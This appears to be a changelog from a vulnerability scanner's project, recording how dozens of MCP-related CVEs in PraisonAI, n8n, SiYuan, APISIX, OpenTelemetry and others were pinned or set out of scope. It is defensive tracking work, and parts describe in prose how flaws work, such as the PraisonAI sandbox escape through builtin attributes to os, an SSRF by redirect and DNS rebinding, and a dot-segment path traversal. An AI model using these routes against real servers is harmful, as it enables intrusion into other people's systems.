records, none of which has changed since its last disposition. Under Sattyam's ruling for this
batch, a record that would be deferred again only because no release exists is closed out of
scope with a row, and reopened if one ships; the sections that deferred them stand as dated
facts. PraisonAI's job-workflow sandbox gets a new pin, measured with the scanner on firing
fixtures and negative ones (tests/test_cve_batch_2026_11_14_deferred.py), and five records
are out of scope. Penpot's bridge rule from 0.6.14 is re-pointed at the npm release that
carries its fix (#872).

### CVE-2026-61438 (#1144): new pin 2026-11-14

**PraisonAI's job-workflow sandbox gets `AAK-PRAISONAI-CVE-2026-61438-001`: PyPI `praisonai`
from 4.6.78, every release, presence-only, HIGH.** NVD: "PraisonAI before 4.6.78 contains a
remote code execution vulnerability in JobWorkflowExecutor._exec_inline_python() due to
insufficient AST validation of workflow script steps." The 2026-11-11 section put the record
on `AAK-MCP-PRAISONAI-CVE-2026-61427-001` for the range its advisory gives, below 4.6.78, and
left the later releases unreported, because no published release fixes it; Sattyam ruled to
report them. Checked in every PyPI wheel of `praisonai` from 4.6.70 to 4.7.24 (87 releases)
and of `praisonai-code` from 0.0.1 to 0.1.21 (86), each against its PyPI SHA-256:
`_exec_inline_python` is byte-identical in `praisonai` from 4.6.70 to 4.6.102 (PyPI has no
4.6.78 to 4.6.80); from 4.6.103 the `praisonai` wheel carries no copy, requires
`praisonai-code` (from 4.6.108 with a lower bound only, `>=0.1.21` in 4.7.24) and loads the
executor from it; and every `praisonai-code` release has the same function. Its import
allowlist holds `os` in all of them.
OSV has no record for `praisonai` at 4.6.81 or 4.7.24, or for `praisonai-code` at 0.1.21.
MervinPraison/PraisonAI#6368, opened on 14 Nov and unmerged, is the first change to the
function.

The advisory's proof does not run as written. Its `import os` step passes the AST check, but
the step runs with builtins that leave out the import function, so the statement fails;
reproduced on Python 3.9 and 3.12 with a namespace built as the wheel builds it, never with
the wheel's own code. The sandbox is broken all the same: attribute access passes with no
check on the attribute's name, and the attributes of an allowed builtin lead to the
`builtins` module and from it to `os`, the route #6368 describes and blocks. So the record
stands, and the new rule's text describes the route that works. The floor rule's description
said the step reaches `os.system`; it now says only that it reaches `os`.

It is a rule of its own, not a moved floor. The floor rule keeps reporting the record below
4.6.78, and the new rule starts at 4.6.78, so each release is reported for it once and none
under a flaw it does not have; raising the 4.6.78 floor would report every later release
under the MCP and workflow records that 4.6.78 fixed. The executor is PraisonAI's own
workflow runner, not MCP, so the rule has no MCP id, as Flowise's did. `praisonai-code` gets
no pin: GHSA-26mh-57q7-jfvr and the CVE record name only `praisonai`, and #6368, which changes
the function in `praisonai-code`'s file, names neither the record nor the advisory and is
unmerged. A project that declares only `praisonai-code` is a stated limitation with a
fixture. Measured with the scanner: 4.6.70 and 4.6.77 fire the floor rule, 4.6.78, 4.6.81,
4.6.102, 4.6.103 and 4.7.24 fire the new rule, and each of those releases gets one finding
that names the CVE. An unversioned `praisonai`, or a range that admits releases on both sides
of 4.6.78, gets both rules' findings, as both limitations say. After `aak update` the feed
holds the record from OSV and, through NVD's `pkg:pypi/praisonai` packageURL, from NVD, both
below 4.6.78: the engine drops the feed's finding on the line where the floor rule reports it,
and the feed is silent from 4.6.81. The bundled feed does not hold it. The record's CVSS 3.1
7.3 sets HIGH.

### CVE-2026-102243 (#850): out of scope 2026-11-14

**SurfSense's MCP connector test route is out of scope: the backend that serves it was
retired without a fix.** NVD: "A vulnerability was identified in MODSetter SurfSense up to
2.0.3. This issue affects some unknown processing of the file
/api/search-source/connectors/mcp/test of the component MCP Connector Integration. Such
manipulation leads to command injection." On 2026-10-24 SurfSense moved its self-hosted
backend to a `legacy` branch, tagged legacy-v0.0.41, and nothing has landed there since; at
that tag `surfsense_backend/app/routes/search_source_connectors_routes.py` is byte-identical
to v2.0.3 (blob 4dd7399d) and still registers `POST /connectors/mcp/test`. The last backend
image, `ghcr.io/modsetter/surfsense-backend:0.0.41`, names that commit (1ce80fb6) in its
revision label, and `latest` is the same build. `main` and the releases from v2.2.4 to v2.3.1 are a
rewritten product shipped as `ghcr.io/modsetter/surfsense`, whose tree has no
`surfsense_backend` and no such route. The repository has no security advisory. The route
belongs to a research app's connector settings, not an MCP server, NVD's "up to 2.0.3"
follows release tags that never matched the backend image's 0.0.x tags, and no fix is coming
to the image a project would name, so it is closed under this batch's ruling. A backend
image tag that fixes the route would make it an image pin, as Obot's was.

### CVE-2026-116109 (#1097): out of scope 2026-11-14

**Continue's MCP server transport is out of scope, non-pinnable.** NVD: "A vulnerability has
been found in continuedev Continue 2.0.0. This vulnerability affects the function
MCPManagerSingleton.setConnections of the file core/config/ConfigHandler.ts of the component
MCP Server Transport. Such manipulation leads to os command injection." Continue 2.0.0 is the
VS Code extension's `v2.0.0-vscode`, and an IDE extension's build is not something a project
file declares. continuedev/continue has cut no release since v2.0.0-vscode and the
v2.1.0-vscode pre-release (2026-06-19), the newest commit on `main` is from 2026-07-21,
`core/context/mcp/MCPManagerSingleton.ts` last changed on 2025-10-01, and the repository has
no security advisory. npm's `@continuedev/cli` is still 1.5.47, which the 2026-10-26 check
found without `MCPManagerSingleton` or `setConnections`, and `@continuedev/core` 1.1.0
(2025-03-14), the newest core on npm, has an older `MCPManagerSingleton` without
`setConnections`; the record names neither package. VulDB's pages, NVD's only references,
still answer 403 to an automated read. A fix shipped in an artifact a project declares would
make it a pin.

### CVE-2026-117567, CVE-2026-117573 and CVE-2026-117570 (#1107, #1110, #1114): out of scope 2026-11-14

**Three VulnCheck records against a commit, each still with no release a project could
name, are out of scope, non-pinnable.** NVD: "esp-mcp through commit 28afddf contains an OS
command injection vulnerability that allows attackers to run arbitrary commands by supplying
shell metacharacters in MCP tool parameters."; "hagent through commit 761eec6 contains an OS
command injection vulnerability that allows MCP clients to execute shell commands by
injecting metacharacters into the args parameter of the hagent_arduino and hagent_esp32
tools."; "Vorota-ai nmap-mcp through commit 3636afa contains an improper allowlist validation
vulnerability in the scan_vulnerabilities tool that lets callers run blocked NSE script
categories." Re-checked on GitHub and the registries: horw/esp-mcp has no tags or releases,
`main` is still 28afddf9 (2025-12-27), horw/esp-mcp#49 is open with no reply, and neither PyPI
nor npm has `esp-mcp`; masc-ucsc/hagent has no tags or releases, `main` is still 761eec62
(2026-10-16), masc-ucsc/hagent#98 is open with no reply, and PyPI's `hagent` (jbheeman/hagent
0.0.1) and npm's `hagent` (avwo/hagent 0.9.3) are other projects; Vorota-ai/nmap-mcp has no
tags or releases, `main` is still 3636afa6 (2026-02-11), Vorota-ai/nmap-mcp#3 is open with no
reply, nothing named `nmap-mcp` is on PyPI or npm, and its server.json lists only a Docker
image the README builds locally, which neither Docker Hub nor GHCR serves under the project's
names. Each runs from a clone or a local build, so a project names nothing a pin reads. A
release on PyPI or npm, a tag that holds the flawed server, or a published image would make
each a pin on that name.

### CVE-2026-100868 (#872): Penpot's bridge rule names its npm fix 2026-11-14

**`AAK-MCP-PENPOT-CVE-2026-100868-001` now says where its fix is published, and its floor
stays 2.18.0.** Checked in the npm tarballs on unpkg: 2.19.1 (10 Nov), published under the
`next` dist-tag, creates the plugin bridge with `host: mcpServer.host`, which defaults to
`localhost` (commit b5274a44); 2.17.0 and 2.15.4, `latest`, still pass only the port. npm has
no 2.18.x and no 2.19.0. Every Penpot tag from 2.18.0 to 2.18.7 carries the fix but reads
2.17.0 in `mcp/package.json` (penpot/penpot#12007, closed on 3 Nov), and 2.19.0 and 2.19.1
read their own numbers. So the floor stays at 2.18.0, Penpot's fixed version, with no
published release between it and 2.19.1. The fix label, description, remediation and
limitations no longer say the fix is not on npm: they name 2.19.1 under `next` and say that
`latest` is still affected, so an unpinned reference is still reported, and so is a launch
that names the `next` dist-tag, which states no version. The negative fixture now holds
2.19.1, a published release, where it held 2.18.0. OSV has no record for `@penpot/mcp` at
2.17.0 or 2.19.1. The other half of #872 is unchanged: `AAK-MCP-OFFICEPPT-CVE-2025-71427-001`
stays presence-only, since PyPI's `office-powerpoint-mcp-server` is still 2.0.7 (2025-12-31),
v2.0.7 is still the newest tag, and GongRzhe/Office-PowerPoint-MCP-Server#33, the fix, is
still open. A fixed PowerPoint release will be a floor edit.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-61438 | 7.3 | `praisonai` (PyPI) | **New pin** `AAK-PRAISONAI-CVE-2026-61438-001` (HIGH): every release from 4.6.78, 4.6.81 to 4.7.24 today, presence-only. Below 4.6.78 it stays on `AAK-MCP-PRAISONAI-CVE-2026-61427-001`. No fixed release. | #1144 |
| CVE-2026-100868 | 6.3 | `@penpot/mcp` (npm) | **Text** of `AAK-MCP-PENPOT-CVE-2026-100868-001` (MEDIUM), floor unchanged at 2.18.0: npm's first fixed release is 2.19.1, under `next`, and `latest` (2.15.4) is still reported. | #872 |
| CVE-2026-102243 | 7.4 | SurfSense backend (`ghcr.io/modsetter/surfsense-backend`) | **Out of scope**: the backend was retired to a legacy branch with the route unfixed, and no image tag fixes it. | #850 |
| CVE-2026-116109 | 6.3 | Continue (IDE extension, `github.com/continuedev/continue`) | **Out of scope**, non-pinnable: IDE extension builds, which no project file declares. No vendor fix. | #1097 |
| CVE-2026-117567 | 7.8 | esp-mcp (`github.com/horw/esp-mcp`) | **Out of scope**, non-pinnable: no tag, release or package; runs from a clone. Affected through 28afddf; no fix. | #1107 |
| CVE-2026-117573 | 7.8 | hagent (`github.com/masc-ucsc/hagent`) | **Out of scope**, non-pinnable: no tag, release or package; runs from a clone. Affected through 761eec6; no fix. | #1110 |
| CVE-2026-117570 | 5.2 | nmap-mcp (`github.com/Vorota-ai/nmap-mcp`) | **Out of scope**, non-pinnable: no tag, release, package or published image. Affected through 3636afa; no fix. | #1114 |

CVSS is each record's CVSS 3.1 score: VulDB's for SurfSense and Continue, VulnCheck's for
esp-mcp, hagent, nmap-mcp and PraisonAI, and Penpot's as its 0.6.14 row gives it.

## 2026-11-14 (v0.6.37): eleven VulnCheck n8n records, one new MCP pin and nine in the advisory feed

VulnCheck published eleven records for npm `n8n` on 13 Nov, CVE-2026-126381 to CVE-2026-126391,
from advisories n8n published on 28 Oct. The watcher filed four as `pin floor stale` against
`AAK-MCP-N8N-CVE-2026-72768-001` (#1242 to #1245), whose floor is 2.41.4 with 2.42.0 as an
`also` range, and holds seven behind its back-pressure cap. Each is read here against NVD's API
record, its CVE record, the repository's GitHub advisory, OSV and the published npm packages, all
on 2026-11-14. NVD text is quoted from the API records, which are saved unedited under
tests/fixtures/nvd_cna. n8n pins its internal packages (`n8n-nodes-base`,
`@n8n/n8n-nodes-langchain`, `@n8n/backend-network`, `@n8n/expression-runtime`, `@n8n/mcp-browser`)
to exact versions, so each fix was read in the package an n8n release pins, at 1.123.88 and
1.123.89, 2.45.4 and 2.45.5, 2.46.0 and 2.46.1, and on the other lines a record names; the image
record was read in the n8n Dockerfile at each release tag. Lower bounds are the records' unless a
paragraph says it read one. npm has no 3.x release, so each record's 3.0.0 range is untested on a
real artifact. OSV holds each record only as an NVD import under its CVE id with git commit
ranges, which AAK's OSV half does not read. Measured with the scanner in
tests/test_cve_batch_2026_11_14_n8n.py.

**n8n's MCP OAuth open redirect and Browser Use file read (CVE-2026-126386, CVE-2026-126387) get
`AAK-MCP-N8N-CVE-2026-126386-001`: npm `n8n` from 1.120.0 below 1.123.89, from 2.0.0 below
2.45.5, and 2.46.0, MEDIUM.** NVD, CVE-2026-126386: "n8n before 1.123.89, 2.x before 2.45.5,
2.46.x before 2.46.1, and 3.x before 3.0.1 contains an open redirect vulnerability in the
unauthenticated MCP OAuth dynamic client registration flow, which accepts arbitrary redirect_uri
values via the /mcp-oauth/register endpoint." CVE-2026-126387: "n8n before 2.46.1 contains an
arbitrary file read vulnerability that allows authenticated members to read server files by
supplying absolute paths to the Browser Use browser_upload tool." Its CNA data and
GHSA-9qx8-fhxv-w794 also name 2.45.5. Both are on n8n's MCP surface: the first is the OAuth
server n8n's MCP server authorizes clients through (GHSA-rc3w-8jc8-7x3w), and the second is a
tool of `@n8n/mcp-browser`, which n8n serves to its Instance AI assistant as a local MCP server
and which, in remote mode, Playwright resolves on the n8n server. Checked in the npm packages: the
`/mcp-oauth/register` and `/mcp-oauth/authorize` routes first ship in 1.120.0 (1.119.2 has
neither), and the authorization-request check that 1.123.89, 2.45.5 and 2.46.1 put in front of
the MCP SDK's authorize handler (`authorizationRequestValidator`) is absent at 1.120.0, 1.121.0,
1.123.88, 2.0.0, 2.10.0, 2.30.0, 2.41.4, 2.44.7, 2.45.4 and 2.46.0 and present at 1.123.89,
2.45.5, 2.45.7, 2.46.1, 2.47.7 and 2.48.4. Browser Use first ships in 2.29.0 (2.28.0 and 2.28.7
have none), which pins `@n8n/mcp-browser` 0.12.0 and builds its tools in remote mode;
`browser_upload` is listed unconditionally in mcp-browser 0.12.0, 0.19.0 and 0.25.0, the release
n8n 2.45.4 and 2.46.0 pin, and 0.25.1, which 2.45.5 and 2.46.1 pin, leaves it out in remote mode.
The HIGH rule reports below 2.41.4 for its own flaws, and raising its floor would report 2.41.4 to
2.45.4 under them; these two are lower and of another class, so they get a rule of their own, one
for both since they share the package, the severity and the fixed releases, with the file read's
range inside the redirect's. Both records start at the first release, which the source does not
bear out, so the rule starts at 1.120.0, and 2.0.0 to 2.28.x carry only the redirect. `latest` is
2.47.7, fixed, so a stated version is required, and an unversioned n8n is still reported by three
rules, not four. The rule reads the version, not whether MCP access or Browser Use is turned on
(1.123.88 answers the OAuth endpoints only while MCP access is on). Measured with the scanner:
1.120.0, 1.123.88, 2.0.0, 2.29.0, 2.45.4, 2.46.0 and `^2.45.5` fire, and 1.119.2, 1.123.89,
2.45.5, 2.46.1, 2.47.7 and `latest` do not. After `aak update` the advisory feed reads both
records from the first release: where the rule reports the line the engine drops the feed's
finding, and below 1.120.0, and for the file read on 1.123.89 and later 1.x releases, the feed
reports them alone.

**#1242 to #1245 and five held records stay in the advisory feed: `AAK-KNOWN-VULN-001` reports
all nine after `aak update`, and no pin moves.** None is on n8n's MCP surface, and none of their
advisories names an MCP path. The watcher titled four against the HIGH rule because their ranges
run past its 2.41.4 floor; that rule reports defects on n8n's MCP surface, and a floor raise would
report 2.41.4 to 2.45.4 under its flaws, so the floor stays, as on 2026-11-07 and 2026-11-11.

- CVE-2026-126383 (#1242), NVD: "n8n before 1.123.89, 2.x before 2.45.5, 2.46.x before 2.46.1,
  and 3.x before 3.0.1 contains a NoSQL injection vulnerability in the MongoDB node's Update and
  Find And Replace operations". The node's `buildUpdateFilter` is absent in the n8n-nodes-base
  releases n8n 1.123.88, 2.45.4 and 2.46.0 pin and present in those 1.123.89, 2.45.5, 2.46.1 and
  2.47.0 pin.
- CVE-2026-126385 (#1243): "contains a flaw in the OAuth2 credential callback of the
  dynamic-credential connect flow, which does not verify that the completing browser belongs to
  the user who started the flow." The callback for a dynamic credential checks the signed-in user
  against the one who started the flow in `oauth.service.js` at 2.45.5, 2.46.1 and 2.47.0, and
  skips the check when no one is signed in at 2.45.4 and 2.46.0. It is the OAuth of credentials
  that workflow nodes use, not the MCP OAuth server, and 1.123.89 ships no dynamic-credentials
  module, though the record starts at the first release.
- CVE-2026-126384 (#1244): "bundles a GraphicsMagick version with known vulnerabilities in its
  official Docker image, which the Edit Image node uses to process images." The fix is in the
  image alone: the n8n Dockerfile at the 1.123.89, 2.45.5, 2.46.1 and 2.47.0 tags restricts
  GraphicsMagick to its primary coders and deletes the msl, mvg, pcd, svg and url coder modules,
  and at 1.123.88, 2.45.4 and 2.46.0 does neither; the Edit Image node is the same file in the
  n8n-nodes-base releases n8n 2.45.4 and 2.45.5 pin. The feed reads the CNA's `pkg:npm/n8n`, so it
  reports an npm declaration of n8n by version, while an npm install's exposure depends on the
  host's own GraphicsMagick. AAK reads no `n8nio/n8n` or `docker.n8n.io/n8nio/n8n` image tag: a
  compose file and a Dockerfile naming 2.45.4 get no n8n finding with every record cached, as the
  n8n rules' limitations say. The Edit Image node is a workflow node, so no image pin is added.
- CVE-2026-126391 (#1245): "n8n before 1.123.89 contains an insufficient isolation vulnerability
  in workflow expression evaluation that allows authenticated users to escape the sandbox." Its
  CNA data and GHSA-gx3v-3x3v-f8r5 also name 2.45.5, 2.46.1 and 3.0.1. The fix widens the list of
  property names the runtime sanitizer of `@n8n/expression-runtime` denies, absent in the
  releases n8n 1.123.88, 2.45.4 and 2.46.0 pin and present in those 1.123.89, 2.45.5, 2.46.1 and
  2.47.0 pin. Any path that writes a workflow reaches it, and the advisory names none.
- CVE-2026-126381 (not filed): "n8n before 2.43.5, 2.44.x before 2.44.1, and 3.x before 3.0.1
  contains an SQL injection vulnerability in the Vector Store (OracleDB) node". The node's filter
  key check is absent in the n8n-nodes-langchain releases n8n 2.43.4 and 2.44.0 pin and present in
  those 2.43.5, 2.44.1 and 2.45.4 pin; the releases 1.123.88 and 1.123.89 pin have no OracleDB
  vector store node, though the record starts at the first release. The node can serve an AI
  Agent as a retrieval tool, but the filter key is a node parameter the workflow fills, and the
  advisory names webhook input.
- CVE-2026-126382 (not filed): "n8n before 2.38.0 and 3.x before 3.0.1 contains a missing
  authentication vulnerability in the Asana Trigger". From 2.38.0 the trigger takes the secret
  from Asana's create-webhook response instead of any request's header: absent in the
  n8n-nodes-base release n8n 2.37.11 pins, present in those 2.38.0 and 2.45.4 pin.
- CVE-2026-126388 (not filed): "n8n before 2.46.1 contains a credential exposure vulnerability
  that forwards Authorization headers and basic auth credentials on cross-origin redirects". Its
  CNA data also names 2.45.5. `@n8n/backend-network` defaults the option to on in 1.19.3 and
  1.20.0, which n8n 2.45.4 and 2.46.0 pin, and to off in 1.19.4, 1.20.1 and 1.21.0, which 2.45.5,
  2.46.1 and 2.47.0 pin. The 1.x line, for which the record names no fix, was not read.
- CVE-2026-126389 (not filed): "n8n before 1.123.89 contains an authentication bypass
  vulnerability in the Chat Trigger"; its CNA data also names 2.45.5, 2.46.1 and 3.0.1. From the
  fixed releases the setup route answers 404 outside hosted chat: absent in the
  n8n-nodes-langchain releases n8n 1.123.88, 2.45.4 and 2.46.0 pin, present in those 1.123.89,
  2.45.5, 2.46.1 and 2.47.0 pin. A Chat Trigger often fronts an AI Agent, and the bypass reads a
  named session's history, but the defect is the trigger's webhook authentication, the class of
  the Asana Trigger record, not an agent node or MCP code, and the LangChain Code node's
  CVE-2026-119408 went to the feed on 2026-11-07.
- CVE-2026-126390 (not filed): "n8n before 1.123.89 contains a credential leakage vulnerability in
  the NocoDB node"; its CNA data also names 2.45.5, 2.46.1 and 3.0.1. The node's same-origin check
  before it sends its token is absent in the n8n-nodes-base releases n8n 1.123.88, 2.45.4 and
  2.46.0 pin and present in those 1.123.89, 2.45.5, 2.46.1 and 2.47.0 pin.

VulnCheck's CNA records name `pkg:npm/n8n`, so `aak update` maps all eleven with no map row.
Measured with the scanner on a feed holding each record as `nvd_feed` converts it: an npm
lockfile resolving n8n 2.45.4 reports seven of the nine and the new rule, and no older n8n pin
fires; 2.45.5, 2.46.1 and 2.47.7 report none; 1.123.89 reports CVE-2026-126381,
CVE-2026-126382, CVE-2026-126385 and CVE-2026-126388, whose records name no 1.x fix. The feed
reports CVE-2026-126383, -126384, -126385 and -126391 at HIGH and the rest at MEDIUM; it has no
LOW, so CVE-2026-126388 and CVE-2026-126390, CVSS 3.7, report at MEDIUM. None is bundled, since
tests/test_pin_floors_vs_advisories.py holds the bundled feed to the pins, so without
`aak update` none is reported. With the new rule's rows read, the only releases the eleven records
list that no n8n row reports are the 3.x line, which npm does not have, and this section names
all eleven, so the watcher does not file them again.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-126381 | 6.3 | `n8n` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports below 2.43.5, 2.44.0 to 2.44.1 and 3.0.0 to 3.0.1. No pin. | not filed |
| CVE-2026-126382 | 5.4 | `n8n` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports below 2.38.0 and 3.0.0 to 3.0.1. No pin. | not filed |
| CVE-2026-126383 | 8.2 | `n8n` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports below 1.123.89, 2.0.0 to 2.45.5, 2.46.0 to 2.46.1 and 3.0.0 to 3.0.1. No pin. | #1242 |
| CVE-2026-126384 | 7.5 | `n8n` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports an npm `n8n` below 1.123.89, 2.0.0 to 2.45.5, 2.46.0 to 2.46.1 and 3.0.0 to 3.0.1; the `n8nio/n8n` image tag, where the fix is, is not read. No pin. | #1244 |
| CVE-2026-126385 | 7.7 | `n8n` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports below 2.45.5, 2.46.0 to 2.46.1 and 3.0.0 to 3.0.1. No pin. | #1243 |
| CVE-2026-126386 | 4.7 | `n8n` (npm) | **New pin** `AAK-MCP-N8N-CVE-2026-126386-001` (MEDIUM): 1.120.0 up to 1.123.89, 2.0.0 up to 2.45.5, and 2.46.0, a stated version required. | not filed |
| CVE-2026-126387 | 5.3 | `n8n` (npm) | **New pin**, the same rule `AAK-MCP-N8N-CVE-2026-126386-001`: Browser Use ships from 2.29.0, inside the rule's range, and is fixed in 2.45.5 and 2.46.1. | not filed |
| CVE-2026-126388 | 3.7 | `n8n` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports below 2.45.5, 2.46.0 to 2.46.1 and 3.0.0 to 3.0.1, at MEDIUM. No pin. | not filed |
| CVE-2026-126389 | 5.4 | `n8n` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports below 1.123.89, 2.0.0 to 2.45.5, 2.46.0 to 2.46.1 and 3.0.0 to 3.0.1. No pin. | not filed |
| CVE-2026-126390 | 3.7 | `n8n` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports below 1.123.89, 2.0.0 to 2.45.5, 2.46.0 to 2.46.1 and 3.0.0 to 3.0.1, at MEDIUM. No pin. | not filed |
| CVE-2026-126391 | 7.5 | `n8n` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports below 1.123.89, 2.0.0 to 2.45.5, 2.46.0 to 2.46.1 and 3.0.0 to 3.0.1. No pin. | #1245 |

CVSS is each record's CVSS 3.1 score, VulnCheck's.

Dispositioned at 2026-11-14T05:30:00Z.

## 2026-11-14 (v0.6.37): #1237, #1246 and two held records, two new image pins, one record in the bundled advisory feed, one out of scope

The watcher filed #1237 on 12 Nov and #1246 on 13 Nov, and holds CVE-2026-126360 and
CVE-2026-126393 behind its back-pressure cap, so those two have no issue yet. Each is read
here against NVD's API record, its CVE record, OSV and the published artifacts, all on
2026-11-14, and NVD text is quoted from the API records. Two get image pins, each measured
with the scanner on a firing fixture and a negative one
(tests/test_cve_batch_2026_11_14_misc.py) after its range was read in the source at the
tags: SiYuan's MCP `skill` tool, on the image AAK already reads for SiYuan, and Apache
APISIX's `openapi-to-mcp` plugin, whose 3.19.0 and 3.20.0 images were read too.
OpenTelemetry's record is a flaw in the tracing library that the MCP Python SDK 2.x
requires, so its OSV record joins the bundled advisory feed, as anyio's two did on
2026-11-07. Opera Neon's MCP Hub is a browser built-in that no project file declares. None of
the four CVE records names a package that `nvd_feed` maps.

### CVE-2026-126393 (not filed): new image pin 2026-11-14

**SiYuan gets `AAK-MCP-SIYUAN-CVE-2026-126393-001`: the image `b3log/siyuan` from v3.7.0
below v3.8.10, MEDIUM.** NVD: "SiYuan before 3.8.10 contains a server-side request forgery
vulnerability in the skill-install download path because fetchBytes performs only a
parse-time hostname check instead of using ssrfSafeClient. Attackers can supply a skill URL
via the MCP skill install action that redirects or DNS-rebinds to loopback addresses,
reaching internal services and metadata endpoints." GHSA-6pg3-pqxw-jm82 traces it from the
MCP `skill` tool's `install` action to `downloadSkillSource`, which checks the host once with
`CheckHostSSRF`, and `fetchBytes`, which downloads through `httpclient.NewBrowserRequest()`, a
client that resolves the name again when it connects and follows a redirect without checking
it. The advisory notes that `install` is declared a local write, so an agent steered by
injected text needs a confirmation or a pre-approved setting. This one differs from
CVE-2026-126776 (#1230), ruled out of scope on 2026-11-12: that traversal needed Windows path
rules, while this download behaves the same on the Linux builds the image carries, and its
entry point is one of the kernel's MCP tools, the surface the two SiYuan image rules already
pin. Checked in the source at the tags: `kernel/mcp` is absent at v3.6.5;
`kernel/mcp/tools/skill.go` with `install` and `kernel/util/skill.go` with that `fetchBytes`
ship in v3.7.0-rc.1 and are the same in that respect at v3.7.0, v3.8.0, v3.8.8 and v3.8.9;
3e1b977e ("Route skill downloads through the SSRF-safe client", 2026-10-29) downloads through
`ssrfSafeClient`, which dials only the checked address, and checks every redirect, and is in
v3.8.10 and not v3.8.9. The advisory gives no lower bound and NVD starts at 0, so the pin
starts where the MCP tool ships, as the CVE-2026-116168 rule does. Docker Hub has no v3.7.0
dev or beta image; v3.7.0-rc.1 and rc.2 read as 3.7.0 and are reported. Every v3.8.10
pre-release tag, from alpha.1 on 31 Oct, was pushed after the fix and contains it, and
`latest` was the v3.8.10 digest on 2026-11-14, so an untagged reference is not reported. Tags
from v3.7.0 below v3.8.9 also fire one or both of the other SiYuan image rules, for their own
flaws; v3.8.9 fires this one alone. OSV has no record of the CVE or the GHSA, and the CVE
record names a vendor and a product with no packageURL, so the advisory feed does not report
it.

### CVE-2026-124726 (#1246): new image pin 2026-11-14

**Apache APISIX gets `AAK-MCP-APISIX-CVE-2026-124726-001`: the image `apache/apisix` from
3.19.0 below 3.20.0, MEDIUM.** NVD: "A caller of the MCP endpoint can invoke endpoints the
OpenAPI document never declared, under the declared tool's HTTP method, using the credentials
the Route adds. This issue affects Apache APISIX: from 3.19.0 before 3.20.0." The CVE record
is titled "openapi-to-mcp tool call can reach an API path the document does not declare".
APISIX is a general API gateway, but the flaw is in its MCP code: the `openapi-to-mcp` plugin
serves an OpenAPI document's operations as MCP tools on a Route and sends each call to the
Route's `base_url` with the Route's headers, and in 3.19.0 it fills the path template with the
caller's path parameters after `ngx.escape_uri`, which leaves dots alone, and checks no
segment, so a value of two dots fills a segment the receiving server resolves away. That is
the line the self-hosted apps of 2026-11-11 drew: a flaw in an app's own MCP code is pinned by
image tag (SiYuan, ezBookkeeping, Trawl, Dagu), and a flaw in general code that MCP shares is
not (Vikunja, and ByteStash on 2026-11-12). The MCP gateways AAK reads by image (IBM
ContextForge, Unla, Amazon's MCP Gateway & Registry) are pinned the same way. Checked in the
source and the images: `apisix/plugins/openapi-to-mcp` is absent at 3.18.0 and ships in
3.19.0 (e564adb8, #13942); 77055643 (#14154, "confine a path parameter to one path segment",
2026-11-06) refuses a value holding a separator unless the Route sets
`allow_encoded_path_separators`, and any value that leaves an empty or dot segment, and is in
3.20.0 and not in 3.19.0, which was cut from a branch without it. `tools/handler.lua` in the
amd64 3.19.0-debian image is byte-identical to the 3.19.0 tag's, and in the 3.20.0-debian
image to the 3.20.0 tag's. Docker Hub tags each release `X.Y.Z-debian`, `-ubuntu` and
`-redhat`, with no two-part tags, and `latest` was the 3.20.0-ubuntu build on 2026-11-14 (the
same amd64 config), so only the three 3.19.0 tags are reported. The apisix-docker example
takes its tag from a variable with a default, and the official Helm chart leaves `image.tag`
empty for its appVersion; neither states a version this reader trusts, and the RPM and DEB
packages state none in a file AAK reads. The plugin is in the default plugin list but serves
MCP only on a Route that configures it, and the rule reads the tag, not the Routes; the
limitations say so. npm and PyPI have no `apisix`. OSV has no record of the CVE, and the CVE
record's `pkg:software-id/apache.org/apisix` maps to no feed.

### CVE-2026-126360 (not filed): advisory feed 2026-11-14

**OpenTelemetry's `opentelemetry-api` gets no pin; its OSV record joins the bundled advisory
feed, so `AAK-KNOWN-VULN-001` reports every release below 1.45.2, MEDIUM, without
`aak update`.** NVD: "Prior to 1.45.2, TraceContextTextMapPropagator.extract() in
opentelemetry-api can perform quadratic-time regular-expression backtracking on a malformed
traceparent value containing a trace-context prefix, a long whitespace sequence, and an
embedded newline." And: "JSON-based carriers, including applicable MCP request metadata
integrations, can preserve the required newline depending on the SDK, instrumentation, and
message-size limits." The watcher found it through NVD's keyword feed, on that sentence's
"MCP"; the package is in no pin table. The MCP surface is real. Checked in the PyPI wheels:
the MCP Python SDK, `mcp`, has no OpenTelemetry code from 1.20.0 to 1.29.1, the newest 1.x;
every 2.x release from 2.0.0a1 to 2.3.0, the newest, requires `opentelemetry-api>=1.28.0` and
has a server middleware that passes each request's `params._meta` to
`opentelemetry.propagate.extract`, and from 2.0.0b1 that middleware, `OpenTelemetryMiddleware`,
is installed on every low-level server by default. The API's default propagators
(`tracecontext,baggage`) run the trace-context parser on it, so a client of a Python MCP
server on SDK 2.x that resolves `opentelemetry-api` below 1.45.2 can delay the server's other
requests with one large message. The flaw and the fix are the tracing library's, not the
SDK's, the shape of anyio's two advisories, which joined the bundled feed because Python MCP
servers get anyio through the SDK. The parser's pattern is the same in the 1.28.0 and 1.45.1
wheels, and 1.45.2 (29 Oct) refuses a `traceparent` longer than 512 characters before
matching; `mcp` sets no upper bound, so a fresh resolution takes 1.45.2, and a lockfile
written before 29 Oct may not. GHSA-mf5v-w3w3-f6cg, as OSV returns it, names
`opentelemetry-api` from 0 below 1.45.2 with GitHub's CVSS 3.1 vector, and it is bundled
unedited (saved under tests/fixtures/cves/cve-2026-126360-opentelemetry/osv). Measured with
the scanner on the bundled feed in an empty HOME: an MCP server's uv.lock resolving `mcp`
2.3.0 and `opentelemetry-api` 1.45.1 fires once at MEDIUM and names 1.45.2, a
requirements.txt pinning 1.45.1 fires, 1.28.0 is in the range, and 1.45.2 does not fire.
AAK-KNOWN-VULN-001 reports the package in any project that locks it, MCP server or not, as it
does anyio. OSV also holds the CVE as an NVD import with only git ranges, which the feed does
not read.

### CVE-2026-123139 (#1237): out of scope 2026-11-14
